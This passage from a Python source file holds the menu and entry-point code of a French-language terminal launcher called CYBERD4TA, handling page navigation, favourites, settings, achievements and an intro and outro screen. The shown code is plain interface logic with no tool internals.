                count_fmt="{n} liens", hint="Clique sur un lien pour l'ouvrir dans le navigateur.")


def _compose_main(page_idx):
    page = PAGES[page_idx]

    def compose(hm, two_line, limit, sel):
        fr = _Frame(sel)
        for l in _hdr_lines(hm):
            fr.add(l)
        _add_tabs(fr, page_idx)
        entries = []
        for i, t in enumerate(page["items"]):
            entries.append({"name": t.name, "desc": t.desc, "act": ("tool", page_idx, i),
                            "star": (("fav", page_idx, i), (page_idx, i) in State.favorites)})
        _add_list(fr, page["title"], f"{len(entries)} modules", entries, two_line, limit)
        if hm != "mini":
            _add_block(fr, _status_bar_text())
        _add_hint(fr, "Clique sur un outil pour le lancer · ☆ = epingler en favori · "
                      "onglets = changer de page · molette / fleches aussi")
        _add_buttons(fr, [
            ("◀ Page precedente", ("page_rel", -1)), ("Page suivante ▶", ("page_rel", 1)),
            ("⌕ Recherche rapide", ("search",)), ("★ Mes favoris", ("favs",)),
            ("⏱ Recents", ("recents",)), ("❀ Ressources", ("res",)),
            ("⚙ Reglages", ("settings",)), ("? Aide", ("help",)), ("✕ Quitter", ("quit",)),
        ])
        return fr

    return compose


def main_menu():
    """Menu principal 100 % cliquable (souris) ; fleches/Entree en secours."""
    page_idx, sel = 0, 0
    keymap = {
        "LEFT": ("page_rel", -1), "RIGHT": ("page_rel", 1),
        "q": ("quit",), "/": ("search",), "?": ("help",), "a": ("help",),
        "s": ("settings",), "g": ("settings",), "r": ("res",),
        "1": ("page", 0), "2": ("page", 1), "3": ("page", 2),
        "4": ("page", 3), "5": ("page", 4), "6": ("page", 5),
        "f": lambda h: (("fav", h["act"][1], h["act"][2]) if h and h["act"][0] == "tool" else None),
    }
    while True:
        if page_idx not in State.visited:
            State.visited.add(page_idx)
            if check_achievements(silent=True):
                save_config()
        try:
            act, sel = run_screen(_compose_main(page_idx), keymap, sel)
        except (EOFError, KeyboardInterrupt):
            break
        kind = act[0]
        if kind == "quit":
            break
        if kind == "page":
            if act[1] != page_idx:
                slide_transition(1 if act[1] > page_idx else -1)
            page_idx, sel = act[1], 0
        elif kind == "page_rel":
            slide_transition(act[1])
            page_idx, sel = (page_idx + act[1]) % len(PAGES), 0
        elif kind == "tool":
            run_tool(act[1], act[2])
        elif kind == "fav":
            key = (act[1], act[2])
            State.favorites.symmetric_difference_update({key})
            save_config()
        elif kind == "search":
            command_palette()
        elif kind == "favs":
            show_favorites()
        elif kind == "recents":
            show_recents()
        elif kind == "res":
            resources_hub()
        elif kind == "settings":
            settings_screen()
        elif kind == "help":
            help_screen()



def main():
    if sys.version_info < (3, 8):
        sys.exit("CYBERD4TA necessite Python 3.8 ou plus recent (version actuelle : %s)." % platform.python_version())
    if not interactive_tty():
        sys.exit("CYBERD4TA est interactif (souris + clavier) : lance-le dans un vrai terminal.")
    load_config()
    skip_intro = "--fast" in sys.argv or "--no-intro" in sys.argv or not SETTINGS["intro"]
    try:
        go = True
        if not skip_intro:
            try:
                go = intro()
            except KeyboardInterrupt:
                sys.stdout.write(RESET + "\n")  # Ctrl+C : on saute l'intro
        if go:
            main_menu()
    except KeyboardInterrupt:
        pass
    save_config()
    outro_sequence()
    clear()
    print()
    print_banner_static()
    print()
    cprint(f"{MID}{PETAL} Session fermee · {rank_for(State.xp)} · {State.xp} XP total {PETAL}{RESET}")
    cprint(f"{DIM}À bientôt, reste curieux et reste éthique.{RESET}")
    print()


if __name__ == "__main__":
    main()
